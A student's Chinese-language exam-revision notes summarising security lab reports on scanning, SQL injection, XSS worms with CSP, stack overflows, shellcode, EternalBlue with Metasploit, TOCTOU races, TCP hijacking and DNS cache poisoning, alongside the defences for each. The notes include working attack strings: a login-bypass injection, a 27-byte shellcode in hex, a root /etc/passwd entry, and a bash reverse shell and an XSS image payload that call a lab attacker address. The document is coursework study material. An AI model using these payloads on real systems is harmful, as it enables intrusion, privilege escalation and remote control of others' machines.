# Notes: 实验报告与备考发现

## Sources
- `homework/`：12 个实验的报告文件（PDF/DOCX，共 15 个报告文件）与实验代码压缩包
- markitdown 0.1.9 转换输出：`实验报告提取/`（共 13 个 Markdown，含 lab11 旧/更新两版）
- 老师复习重点（已整理在 `期末复习/00_复习总纲与备考计划.md`）
- `课程PPT/2026新版PPT/`、`复习网站/`：已有复习资料
- `实验报告提取/` 内的报告正文用于原题与现象分析

## markitdown 转换结果

| 实验 | 报告正文实际主题 | 转换文件 | 与复习重点的关系 |
|---|---|---|---|
| lab01 | 子域名收集（Bing 改 Baidu） | lab01-陈思妍-2023141420127.md | 第2章公开信息收集（被动）、动态反爬 |
| lab02 | 端口扫描：SYN/FIN/Xmas/NULL、Nmap | lab02_doc_2023141420127.md | 第2章扫描原理；Windows/Linux 协议栈差异 |
| lab03 | MD5 碰撞 | lab03_doc_2023141420127.md | 第3章口令/哈希扩展；不一定重点但可出概念题 |
| lab04 | SQL 注入（登录绕过、多语句、UPDATE、修复） | lab04_doc_2023141420127.md | 第4章 SQLi，极可能原题 |
| lab05 | Elgg XSS 与 CSP、蠕虫 | lab05_doc_2023141420127.md | 第4章 XSS/CSRF/会话，极可能原题 |
| lab06 | upload-labs、WebShell | lab06_doc_2023141420127.md | Web 扩展；提纲未重点列出但属第4章扩展 |
| lab07 | 栈溢出 L1-L4（封面上误写 upload） | lab07_doc_2023141420127.md | 第5章栈溢出，极可能原题 |
| lab08 | Shellcode（32/64、call/pop、坏字符） | lab08_doc_2023141420127.md | 第5章 Shellcode，极可能原题 |
| lab10 | 永恒之蓝（MS17-010、MSF、Meterpreter） | lab10_doc_2023141420127.md | 第6章/第5章系统漏洞，可能原题 |
| lab11 | 竞态条件 TOCTOU、Set-UID、protected_symlinks | lab11_doc_2023141420127_updated.md | 第5/6章 Set-UID、最小权限、竞态 |
| lab12 | TCP 攻击（SYN flood、RST、劫持、反向 shell） | lab12_doc_2023141420127.md | 第7章，极可能原题 |
| lab13 | DNS 本地欺骗与远程 Kaminsky | lab13_doc_2023141420127.md | 第7章，极可能原题 |

## 高价值发现（报告中的“原题线索”）

### lab02 扫描
- FIN/Xmas/NULL：开放端口无响应、关闭端口 RST；无响应只能判 Open|Filtered。
- Windows 协议栈对 FIN 探测开放端口也会回 RST；Linux 遵循 RFC 793。
- Scapy TCP 默认 flags="S"；NULL 扫描必须显式 flags=""。
- SYN 半开扫描需 root/管理员权限；Nmap -sS/-sF/-sX/-sN 对应。
- 实验方法：同端口开/停服务、双系统、Scapy+Nmap、sr1+sniff 双重确认。
- 结论：扫描结果是目标协议栈响应特制的“侧写”，不是绝对事实；“无响应”需要设计对照排除抓包失败/权限问题。

### lab04 SQLi
- 登录绕过：`admin' or 1=1#`；`#` 注释 MySQL 后续。
- `'; SELECT 1;#` 不执行：后端 mysqli_query 单语句接口；限制多语句不等于修复。
- UPDATE 注入可改自己工资/他人工资/他人密码。
- 修复：Prepared Statement，SQL 结构与数据分离。

### lab05 XSS/CSRF/CSP
- 报告明确 Q1：`__elgg_ts`/`__elgg_token` 是 ELGG 的 anti-CSRF 参数；XSS 能读同源页面里的 token，因此 CSRF 可被 XSS 绕过。
- Q2：Editor 模式仍可攻击，模式只是包 HTML，不会转义 `<script>`。
- Q3：`if (elgg.session.user.guid != samyGuid)` 防止自感染；删掉会把作者资料也覆盖。
- CSP：`script-src 'self'` 禁止内联与未授权外链；nonce 放行合法内联；非白名单外链被拒；area3 无 nonce 继续 Failed 是正确的。
- 真实坑：`<img src=http://10.9.0.1:5555...>` 在 `nc` 关闭后一直挂起，阻塞 page `load`，导致 `window.onload` 不执行；需要清掉旧 payload。
- 蠕虫：需要 `window.onload` 等 `elgg` 加载；用 `document.getElementById('worm').innerHTML` 取自身；复制到受害者 description；自传播。

### lab07 栈溢出
- L1：offset=(ebp-buf)+4；shellcode 放末尾/NOP 雪橇；ret 指向雪橇。
- L2：只打印 buf、BUF_SIZE 未知 [100,200]；d 4 字节对齐；在 [100,216) 每 4 字节写同一返回地址；ret 指 payload 偏移 300 的纯 NOP 区，不能指向喷洒区。
- L3 64 位：高 2 字节为 0；strcpy 遇 0 停；只需覆盖低 6 字节；shellcode 必须在 RET 前（开头）；offset=(R-B)+8。
- L4：BUF_SIZE=80，d 约 88-104，完整 shellcode 放不下；第一个 0x00 出现在 offset+6；实际复制 d+6 字节；命令设计 `bash#` 注释吸收残留；得到从 socket 读命令的 root bash。
- 坑：bufaddr/ebpaddr 填反会让 offset 为负，Python 负切片写到文件尾，破坏 payload；用字节级自检。
- 栈帧地址与 NOP 雪橇；shellcode 位置；ASLR 关闭/打开。
- 防护：StackGuard（canary 含 0 字节；payload 无 0 会写穿 canary 被检测）；NX（-z noexecstack 使栈不可执行，SIGSEGV）；ASLR 使每次进程地址不同；fork 后布局稳定可爆破。

### lab08 Shellcode
- 32 位：`xor eax,eax` 零；push 倒序构造 `/bin//sh\0`；argv/envp；int 0x80；eax=11。
- 32 位机器码 27 字节：`31c050682f2f7368682f62696e89e3505389e131d231c0b00bcd80`。
- 64 位：rax=59，rdi/rsi/rdx，syscall；先 push 0、把 `h` 写到 [rsp]，再 push `/bin/bas` 小端立即数，形成 9 字节 `/bin/bash`。
- 坏字符：无 0 字节不等于运行时无 0；可用栈生成零、代码段占位运行时改写。
- 两种数据寻址：运行时压栈用 esp；call/pop 把数据放 call 后，用 pop 取地址（代码段需 --omagic 使其可写）。
- 32/64 传参寄存器、系统调用指令差异。

### lab10 永恒之蓝
- SMBv1 445/139；`nmap -p139,445 -sV`；NSE `smb-vuln-ms17-010`；MSF auxiliary 复核。
- 成因：SMBv1 Trans2 请求声明长度与实际数据长度不一致 → srv.sys 内核池缓冲区溢出；内核池布置（Pool Grooming）覆盖函数指针；Ring0 执行 payload。
- MSF 流程：RHOSTS/LHOST/PAYLOAD（x64/meterpreter/reverse_tcp）/PROCESSNAME；getuid=NT AUTHORITY\SYSTEM；hashdump；shell。
- WannaCry；防御：补丁 MS17-010（Win7 KB4012212/月度汇总 KB4012215）、禁用 SMBv1、封禁 445、分段、审计、IDS、EDR/应急。

### lab11 TOCTOU/Set-UID
- 程序 root 所有、setuid：RUID=seed，EUID=0；access() 用真实 UID 检查，fopen() 用有效 UID 打开；符号链接在两次调用间切换造成 TOCTOU。
- Task1：/etc/passwd 加 `test:U6aMy0wojraho:0:0:test:/root:/bin/bash`，密码字段存哈希（空口令魔法值），UID=0 → root；验证后删除。
- Task2.A：sleep(10) 放大窗口；/tmp/XYZ 先指 /dev/null 再指 /etc/passwd。
- Task2.B：基础攻击循环 unlink+symlink；自身两 syscall 之间也有竞态，可能让 vulp 创建 root 所有的 /tmp/XYZ，/tmp 黏滞位导致后续无法操作；用 renameat2(RENAME_EXCHANGE) 原子交换两条链接。
- 防护一：进入 main 后 `seteuid(getuid())` 放弃 root；检查 fopen 返回值；窗口仍在但无特权可利用。
- 防护二：fs.protected_symlinks=1：仅对全局可写+黏滞位目录中“他人所有”的符号链接限制跟随；链接所有者=跟随进程fsuid 或目录所有者时才允许；限制：不保护普通/非黏滞目录、硬链接、自己拥有目录；不能替代最小权限。
- 反复编译后要重新 chown root + chmod 4755；sysctl 读取也需 sudo。

### lab12 TCP
- 三次握手；半开队列 `tcp_max_syn_backlog`；约 1/4 槽位留给 proven destinations；SYN cookie 不分配队列，状态编码进 SYN+ACK 序列号。
- SYN flood：Python 随机源 IP/sport/seq；单实例慢；多实例、把 backlog 调小到 80；C 版更快。
- 队列计数 130 仍能连接：实际容量约 3/4×130；攻击/超时释放平衡；SYN cookie 可能仍开启；proven destination 缓存（`ip tcp_metrics show/flush`）。
- RST：源 IP/port 必须匹配；seq 在服务器接收窗口内；用 `seq + len(payload)`；手工易过期；嗅探后立即发送；tcpdump 纯 ACK 不显示 seq，需带数据。
- 会话劫持：flags PA，seq=next client seq，ack=server next seq，payload 命令；反向 shell：`/bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1`。
- 坑：多条 telnet 会话打偏、ctrl-c sniff 得空列表 IndexError、残留泛洪进程、登录失败与超时≠DoS 成功。
- 反向 shell /dev/tcp 依赖 bash。

### lab13 DNS
- 层级：根 → TLD → 二级域 → 子域；本地递归 DNS 缓存；递归查询/迭代查询。
- 本地 Task1：嗅探用户→本地 DNS，冒充本地 DNS 直接回复（只骗用户，缓存 0 条）。
- Task2：嗅探本地 DNS 出站查询（源端口固定 33333），冒充权威服务器回复，缓存 A 记录；TTL 259200 秒。
- Task3：Authority 段投 NS `example.com NS ns.attacker32.com`；整个域被劫持（mail/ftp 走攻击者）。
- Task4：同时投 google.com NS，BIND 只接受与查询相关的祖先域（bailiwick），google 命中 0。
- Task5：Additional 段三条 A 全部 0 条入缓存（BIND 9.16 更严格）。
- 远程 Kaminsky：16 位 txid 盲猜；随机子域名制造窗口；推荐(referral)格式 `ancount=0, aa=0` 才被 BIND 9.16 接受；攻击.c 高速发送；三层源端口可能被改、二层需手动校验和。
- 防御：DNSSEC、源端口+txid 随机化、bailiwick、限制递归、DoH/DoT、HTTPS/HSTS、缓存清理。

## 报告覆盖缺口（对 90+ 很关键）
- 没有 lab09 报告；现有报告没有 return-to-libc / ASLR-DEP 实操；ret2libc 是老师“重点中的重点”，必须补 mini-lab 与推导。
- 报告没有环境变量攻击 Set-UID 的实操（lab11 只涉及 Set-UID TOCTOU）；需用 PPT/旧讲义和自建实验补。
- 报告没有第1章攻击模型（Kill Chain/ATT&CK/五步法）的题目；需回课件。
- 报告对 IP 欺骗、IP 地址伪造的防护、DNS 防御体系（DNSSEC/DoH）深度不足；需回 PPT。
- 报告没有 OS 提权九种路径的完整覆盖（只有 lab10 永恒之蓝、lab11 SUID/TOCTOU）；需回 PPT 12。
- lab01/03/06/10 的原始题可能作为“实验报告原题”出现在概念/扩展题中，不能完全跳过。
